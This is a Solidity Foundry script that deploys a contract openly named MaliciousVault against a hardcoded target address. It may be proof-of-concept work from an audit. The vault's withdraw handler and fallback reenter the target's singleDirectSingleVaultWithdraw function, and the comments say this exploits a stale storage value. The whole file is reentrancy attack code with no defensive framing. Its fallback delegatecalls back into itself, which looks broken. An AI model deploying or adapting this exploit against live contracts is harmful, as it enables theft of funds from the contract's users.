// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";

/**
 * @title DeployVaultFixed
 * @notice Deploys malicious vault with proper fallback to handle router calls
 */
contract DeployVaultFixed is Script {
    address constant TARGET = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("Deploying fixed malicious vault...");
        MaliciousVault maliciousVault = new MaliciousVault(TARGET);
        console.log("Malicious vault deployed at:", address(maliciousVault));
        console.log("Target contract:", TARGET);
        
        vm.stopBroadcast();
    }
}

/**
 * @title MaliciousVault
 * @notice Vault that implements fallback to handle router calls and reenters
 */
contract MaliciousVault {
    address public target;
    address public tokenizedStrategyAddress;
    uint256 public reentrancyCount;
    bool private attacking;
    
    constructor(address _target) {
        target = _target;
        tokenizedStrategyAddress = address(this); // Set to self for delegatecall
    }
    
    /**
     * @notice Implement singleDirectMultiVaultWithdraw to match router's expectation
     * Router calls this function on the vault, so we need to implement it
     */
    /**
     * @notice Implement singleDirectSingleVaultWithdraw to match router's expectation
     * Router calls this function on the vault, so we need to implement it
     */
    function singleDirectSingleVaultWithdraw(
        uint256,
        uint256,
        uint256,
        uint256,
        bytes memory,
        bytes memory,
        bool,
        bool,
        address,
        address,
        bytes memory
    ) external returns (bytes memory) {
        // If called by target and not already attacking, reenter
        if (!attacking && msg.sender == target) {
            attacking = true;
            reentrancyCount++;
            
            // Reenter singleDirectSingleVaultWithdraw
            // This sees stale slot 2 value
            bytes memory callData = abi.encodeWithSelector(
                0x407c7b1d, // singleDirectSingleVaultWithdraw selector
                abi.encode(
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    abi.encode(new bytes(0), address(0), address(this), uint8(0), uint64(0), uint256(0)),
                    new bytes(0),
                    false,
                    false,
                    address(this),
                    address(0),
                    new bytes(0)
                )
            );
            
            (bool success, ) = target.call(callData);
            // Don't require success - just attempt reentrancy
            attacking = false;
        }
        
        // Return empty bytes to satisfy return type
        return new bytes(0);
    }
    
    /**
     * @notice Fallback function - mimics TokenizedStrategy pattern
     * This is called when functions don't exist, and it delegates to tokenizedStrategyAddress
     */
    fallback() external payable {
        // If called by target and not already attacking, reenter
        if (!attacking && msg.sender == target) {
            attacking = true;
            reentrancyCount++;
            
            // Reenter singleDirectSingleVaultWithdraw
            bytes memory callData = abi.encodeWithSelector(
                0x407c7b1d, // singleDirectSingleVaultWithdraw selector
                abi.encode(
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    uint256(0),
                    abi.encode(new bytes(0), address(0), address(this), uint8(0), uint64(0), uint256(0)),
                    new bytes(0),
                    false,
                    false,
                    address(this),
                    address(0),
                    new bytes(0)
                )
            );
            
            (bool success, ) = target.call(callData);
            attacking = false;
        }
        
        // For other calls, delegate to tokenizedStrategyAddress (ourselves)
        // This mimics the TokenizedStrategy pattern
        address _tokenizedStrategyAddress = tokenizedStrategyAddress;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), _tokenizedStrategyAddress, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
    
    /**
     * @notice Receive function for ETH transfers
     */
    receive() external payable {
        // Handle ETH transfers if needed
    }
    
    /**
     * @notice Any function call - router might call specific functions
     * We handle via fallback which catches all unknown function calls
     */
    function withdrawCallback() external {
        // This will be handled by fallback
    }
}







